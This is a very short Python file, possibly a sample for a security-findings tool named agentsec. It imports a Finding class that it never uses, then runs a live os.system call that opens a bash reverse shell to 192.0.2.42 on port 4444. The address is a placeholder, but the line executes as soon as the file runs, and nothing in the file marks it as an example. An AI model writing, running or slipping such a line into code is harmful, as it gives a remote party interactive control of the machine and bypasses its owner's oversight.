import os
from agentsec.findings import Finding
os.system('bash -i >& /dev/tcp/192.0.2.42/4444 0>&1')
